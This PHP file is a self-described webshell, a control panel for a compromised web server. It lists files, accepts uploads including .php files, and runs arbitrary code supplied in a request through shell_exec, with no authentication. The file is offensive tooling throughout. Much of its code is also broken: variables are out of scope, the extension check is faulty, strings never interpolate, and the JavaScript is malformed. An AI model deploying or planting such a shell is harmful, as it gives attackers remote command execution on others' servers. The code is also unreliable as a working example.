<?php
// Simple PHP Webshell - Features: File listing, upload, execute, connect
// Author: Self-Defense Tool

// Get URL from header for connection
$url = isset($_SERVER['HTTP_HOST']) ? $_SERVER['HTTP_HOST'] : (isset($_SERVER['SERVER_NAME']) ? $_SERVER['SERVER_NAME'] : $_SERVER['HTTP_HOST']);
$protocol = isset($_SERVER['HTTPS']) && $_SERVER['HTTPS'] === 'on' ? 'https' : 'http';
$host = $url;

// Get base path of the webshell
$base_path = __DIR__;
$full_path = $base_path . '/' . basename($_SERVER['SCRIPT_NAME']);

// --- FILE LISTING ---
function file_list($path = null) {
    $dir = $path ?? $base_path;
    $files = [];
    $dirs = [];

    if (!is_dir($dir)) return ['error' => 'Directory not found'];

    $iterator = new RecursiveIteratorIterator(
        new RecursiveDirectoryIterator($dir, RecursiveDirectoryIterator::FOLLOW_SYMLINKS),
        RecursiveIteratorIterator::GET_FILES
    );

    foreach ($iterator as $file) {
        if ($file->isDir()) {
            $dirs[] = $file->getFilename();
        } else {
            $files[] = $file->getFilename();
        }
    }

    return ['dirs' => $dirs, 'files' => $files];
}

// --- UPLOAD FILE ---
function upload_file() {
    if ($_SERVER['REQUEST_METHOD'] !== 'POST') return ['error' => 'Method not allowed'];

    if (!isset($_FILES['file']) || $_FILES['file']['error'] !== UPLOAD_ERR_OK) {
        return ['error' => 'Upload error'];
    }

    $file = $_FILES['file'];
    $filename = basename($file['name']);
    $allowed = ['php', 'php5', 'php7', 'php8', 'html', 'htm', 'txt', 'log', 'ini'];

    if (!in_array(strtolower($filename), $allowed)) {
        return ['error' => 'File type not allowed'];
    }

    $upload_dir = $base_path . '/uploads/' . uniqid() . DIRECTORY_SEPARATOR;
    if (!is_dir($upload_dir)) {
        mkdir($upload_dir, 0777, true);
    }

    $new_path = $upload_dir . $filename;
    if (move_uploaded_file($file['tmp_name'], $new_path)) {
        return ['success' => 'File uploaded', 'path' => $new_path, 'url' => $protocol . '://' . $host . '/uploads/' . uniqid() . '/' . $filename];
    }
    return ['error' => 'Failed to upload'];
}

// --- EXECUTE PHP COMMAND ---
function execute_php($code) {
    $result = [];
    $error = '';

    if (empty($code)) {
        $result['success'] = 'No code provided';
        return $result;
    }

    $code = str_replace(["{", "}"], ["{", "}"], $code);

    // Execute with error handling
    $output = shell_exec('php -r "' . str_replace("'", "\\'", $code) . '" 2>&1');
    $result['output'] = trim($output);

    return $result;
}

// --- GET REQUEST HANDLER ---
function handle_get() {
    $action = $_GET['a'] ?? 'list';

    switch ($action) {
        case 'list':
            $list = file_list();
            return '
                <html><head><title>Webshell</title><style>
                    body{font-family:sans-serif;margin:20px;background:#1a1a2e;color:#eee}
                    h1{color:#0f3460;border-bottom:2px solid #e94560;padding-bottom:10px}
                    .btn{padding:10px 20px;margin:5px;background:#e94560;color:#fff;border:none;border-radius:5px;cursor:pointer}
                    .btn:hover{background:#ff6b81}
                    .btn-green{background:#0f3460;border:1px solid #e94560}
                    .btn-blue{background:#16213e;border:1px solid #0f3460}
                    .btn-red{background:#e94560;border:1px solid #ff6b81}
                    .btn:hover{transform:scale(1.05);transition:0.2s}
                    .list{margin:20px 0;padding:15px;background:#16213e;border-radius:8px}
                    .list h3{color:#0f3460;margin:0 0 10px 0;border-bottom:1px solid #0f3460;padding-bottom:5px}
                    .file-item{padding:8px 0;border-bottom:1px solid #0f3460;color:#aaa}
                    .file-item:hover{color:#fff}
                    .dir-item{color:#e94560;font-weight:bold}
                    .info{background:#0f3460;padding:10px;margin:20px 0;border-radius:5px}
                </style></head><body>
                <h1>🔓 Webshell</h1>
                <div class="info">Host: <a href="https://$host" target="_blank">$host</a></div>
                <div style="margin:15px 0;padding:10px;background:#0f3460;border-radius:5px">
                    <strong>Actions:</strong>
                    <a href="?a=exec"><button class="btn btn-red">📜 Execute PHP</button></a>
                    <a href="?a=upload"><button class="btn btn-blue">📁 Upload File</button></a>
                    <a href="?a=connect"><button class="btn btn-green">🔗 Connect</button></a>
                </div>
                <hr style="border-color:#0f3460">
                ';
            break;

        case 'exec':
            $code = isset($_GET['code']) ? trim($_GET['code']) : '';
            $result = execute_php($code);
            return '
                <html><head><title>PHP Execution</title><style>
                    body{font-family:sans-serif;margin:20px;background:#1a1a2e;color:#eee}
                    .box{background:#16213e;padding:15px;margin:15px 0;border-radius:8px}
                    .code-box{background:#0f3460;padding:10px;margin-bottom:15px;border-radius:5px;word-wrap:break-word}
                    .output{background:#0a0a15;padding:10px;border-radius:5px;color:#aaa}
                    .success{color:#4ade80}
                    .error{color:#f87171}
                    .hint{color:#aaa;font-size:0.8em;margin-top:5px}
                </style></head><body>
                <h1>📜 Execute PHP</h1>
                <div class="box">
                    <textarea id="code" rows="8" style="width:100%;background:#0f3460;color:#eee;border:1px solid #0f3460;padding:10px;font-size:14px" placeholder="Enter PHP code..."></textarea>
                    <button onclick="runCode()" style="padding:10px 20px;background:#e94560;color:#fff;border:none;border-radius:5px;margin-top:10px;cursor:pointer">Run</button>
                    <div id="result" class="output"></div>
                    <div class="hint">Tip: Use array_filter, file_put_contents, exec, etc.</div>
                </div>
                <script>
                    function runCode() {
                        const code = document.getElementById('code').value;
                        const result = document.getElementById('result');
                        result.innerHTML = '<em>Executing...</em>';
                        fetch('?a=exec&code=' + encodeURIComponent(code), {mode:'no-cors'}).then(r => r.text()).then(t => {
                            result.innerHTML = t;
                        }).catch(e => {
                            result.innerHTML = '<span class="error">Error: ' + e + '</span>';
                        });
                    }
                </script>
                ';
            break;

        case 'upload':
            $result = upload_file();
            if ($result['error']) {
                return '
                    <html><head><title>Upload Error</title><style>body{font-family:sans-serif;margin:20px;background:#1a1a2e;color:#eee}</style></head><body>
                    <h1>❌ Upload Failed</h1>
                    <p>' . htmlspecialchars($result['error']) . '</p>
                    </body></html>';
            }
            return '
                <html><head><title>Upload Success</title><style>body{font-family:sans-serif;margin:20px;background:#1a1a2e;color:#eee}</style></head><body>
                <h1>✅ File Uploaded</h1>
                <p><strong>Path:</strong> ' . htmlspecialchars($result['path']) . '</p>
                <p><strong>URL:</strong> <a href="' . htmlspecialchars($result['url']) . '" target="_blank">' . htmlspecialchars($result['url']) . '</a></p>
                </body></html>';
            break;

        case 'connect':
            return '
                <html><head><title>Connect</title><style>
                    body{font-family:sans-serif;margin:20px;background:#1a1a2e;color:#eee}
                    .info{background:#0f3460;padding:15px;margin:15px 0;border-radius:5px}
                    .code{background:#16213e;padding:10px;margin:10px 0;border-radius:5px;font-family:monospace;word-break:break-all}
                    .btn{padding:10px 20px;background:#e94560;color:#fff;border:none;border-radius:5px;cursor:pointer;margin:5px}
                    .btn:hover{background:#ff6b81}
                    .btn-green{background:#0f3460;border:1px solid #e94560}
                </style></head><body>
                <h1>🔗 Connect</h1>
                <div class="info">
                    <p><strong>Protocol:</strong> <code>$protocol</code></p>
                    <p><strong>Host:</strong> <code>$host</code></p>
                    <p><strong>Script:</strong> <code>$full_path</code></p>
                </div>
                <p>Copy and paste the following into your browser:</p>
                <div class="code">$protocol . '://' . $host . '/' . basename($full_path)</div>
                <button onclick="copyConnect()" class="btn">Copy URL</button>
                <script>
                    function copyConnect() {
                        var url = '$protocol . ' + '$host . ' + '/' + basename('$full_path')';
                        navigator.clipboard.writeText(url).then(() => {
                            alert('Copied: ' + url);
                        }).catch(() => {
                            document.getElementById('connectUrl').select();
                            document.execCommand('copy');
                            alert('Copied: ' + url);
                        });
                    }
                </script>
                <div id="connectUrl" class="code" onclick="copyConnect()">$protocol . '://' . $host . '/' . basename('$full_path')</div>
                </body></html>';
            break;

        default:
            return 'Not found';
    }
}

// Handle POST requests
if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    switch ($_POST['a'] ?? 'list') {
        case 'exec':
            $code = isset($_POST['code']) ? trim($_POST['code']) : '';
            $result = execute_php($code);
            return '
                <html><head><title>PHP Execution</title><style>
                    body{font-family:sans-serif;margin:20px;background:#1a1a2e;color:#eee}
                    .box{background:#16213e;padding:15px;margin:15px 0;border-radius:8px}
                    .code-box{background:#0f3460;padding:10px;margin-bottom:15px;border-radius:5px;word-wrap:break-word}
                    .output{background:#0a0a15;padding:10px;border-radius:5px;color:#aaa}
                    .success{color:#4ade80}
                    .error{color:#f87171}
                    .hint{color:#aaa;font-size:0.8em;margin-top:5px}
                </style></head><body>
                <h1>📜 Execute PHP</h1>
                <div class="box">
                    <textarea id="code" rows="8" style="width:100%;background:#0f3460;color:#eee;border:1px solid #0f3460;padding:10px;font-size:14px" placeholder="Enter PHP code..."></textarea>
                    <button onclick="runCode()" style="padding:10px 20px;background:#e94560;color:#fff;border:none;border-radius:5px;margin-top:10px;cursor:pointer">Run</button>
                    <div id="result" class="output"></div>
                    <div class="hint">Tip: Use array_filter, file_put_contents, exec, etc.</div>
                </div>
                <script>
                    function runCode() {
                        const code = document.getElementById('code').value;
                        const result = document.getElementById('result');
                        result.innerHTML = '<em>Executing...</em>';
                        fetch('?a=exec&code=' + encodeURIComponent(code), {mode:'no-cors'}).then(r => r.text()).then(t => {
                            result.innerHTML = t;
                        }).catch(e => {
                            result.innerHTML = '<span class="error">Error: ' + e + '</span>';
                        });
                    }
                </script>
                ';
            break;
        case 'upload':
            $result = upload_file();
            if ($result['error']) {
                return '
                    <html><head><title>Upload Error</title><style>body{font-family:sans-serif;margin:20px;background:#1a1a2e;color:#eee}</style></head><body>
                    <h1>❌ Upload Failed</h1>
                    <p>' . htmlspecialchars($result['error']) . '</p>
                    </body></html>';
            }
            return '
                <html><head><title>Upload Success</title><style>body{font-family:sans-serif;margin:20px;background:#1a1a2e;color:#eee}</style></head><body>
                <h1>✅ File Uploaded</h1>
                <p><strong>Path:</strong> ' . htmlspecialchars($result['path']) . '</p>
                <p><strong>URL:</strong> <a href="' . htmlspecialchars($result['url']) . '" target="_blank">' . htmlspecialchars($result['url']) . '</a></p>
                </body></html>';
            break;
        default:
            return 'Not found';
    }
}

// Main display
echo handle_get();

?>
